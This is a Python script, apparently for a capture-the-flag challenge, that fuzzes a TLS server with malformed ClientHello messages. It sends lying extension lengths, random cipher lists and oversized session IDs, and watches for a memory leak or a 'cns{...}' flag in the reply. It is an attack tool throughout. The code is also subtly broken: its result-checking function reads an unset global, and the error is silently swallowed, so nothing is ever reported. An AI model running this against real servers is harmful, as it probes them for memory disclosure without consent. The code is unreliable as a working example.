#!/usr/bin/env python3
"""Fuzz the ClientHello for a handshake-time memory disclosure (ServerHello/extra data)."""
import socket, struct, os, re, random, sys
import probe2 as P
u16 = lambda n: struct.pack(">H", n)
u24 = lambda n: struct.pack(">I", n)[1:]
FLAG = re.compile(rb"cns\{[^}]*\}")

def send(exts, ciphers, sid=b"", ver=b"\x03\x03", extra=b""):
    s = socket.create_connection((P.HOST, P.PORT), timeout=6); s.settimeout(3)
    body = ver + os.urandom(32) + bytes([len(sid)]) + sid + u16(len(ciphers)) + ciphers + b"\x01\x00" + u16(len(exts)) + exts + extra
    ch = b"\x01" + u24(len(body)) + body
    s.sendall(b"\x16\x03\x01" + u16(len(ch)) + ch)
    data = b""
    try:
        while True:
            t, d = P.recv_record(s)
            if t is None or t == 21: break
            data += d
            if b"\x0e\x00\x00\x00" in data: break
            if len(data) > 20000: break
    except Exception:
        pass
    s.close()
    return data

def main():
    N = int(sys.argv[1]) if len(sys.argv) > 1 else 400
    best = b""
    for i in range(N):
        kind = i % 6
        try:
            if kind == 0:
                # random extension blob
                exts = os.urandom(random.randint(0, 64))
            elif kind == 1:
                # SNI whose name-list length lies
                exts = b"\x00\x00" + u16(2) + b"\x00" + u16(random.randint(0, 4000))
            elif kind == 2:
                # supported_groups lying length
                exts = b"\x00\x0d" + u16(2) + u16(random.randint(0, 4000))
            elif kind == 3:
                # cipher list length lies (handled below)
                exts = b""
                ciphers = os.urandom(random.randint(0, 64))
                data = send(exts, ciphers)
                _check(data)
                continue
            elif kind == 4:
                # huge sid
                data = send(b"", bytes.fromhex("009c"), sid=os.urandom(random.randint(0, 255)))
                _check(data)
                continue
            else:
                exts = b"\x00\x0f" + u16(random.randint(0, 8)) + os.urandom(random.randint(0, 8))
            data = send(exts, bytes.fromhex("009c"))
            _check(data)
        except Exception:
            continue
    print("fuzz done")

res = []
def _check(data):
    global best
    if len(data) > len(best):
        best = data
    m = FLAG.search(data)
    if m:
        print("FLAG in handshake response:", m.group().decode(), flush=True)
    # a leak would show as response much larger than the normal ~1000B
    if len(data) > 1400 and len(data) < 4000:
        print(f"anomalous response len={len(data)} tail={data[-32:].hex()}", flush=True)

if __name__ == "__main__":
    main()
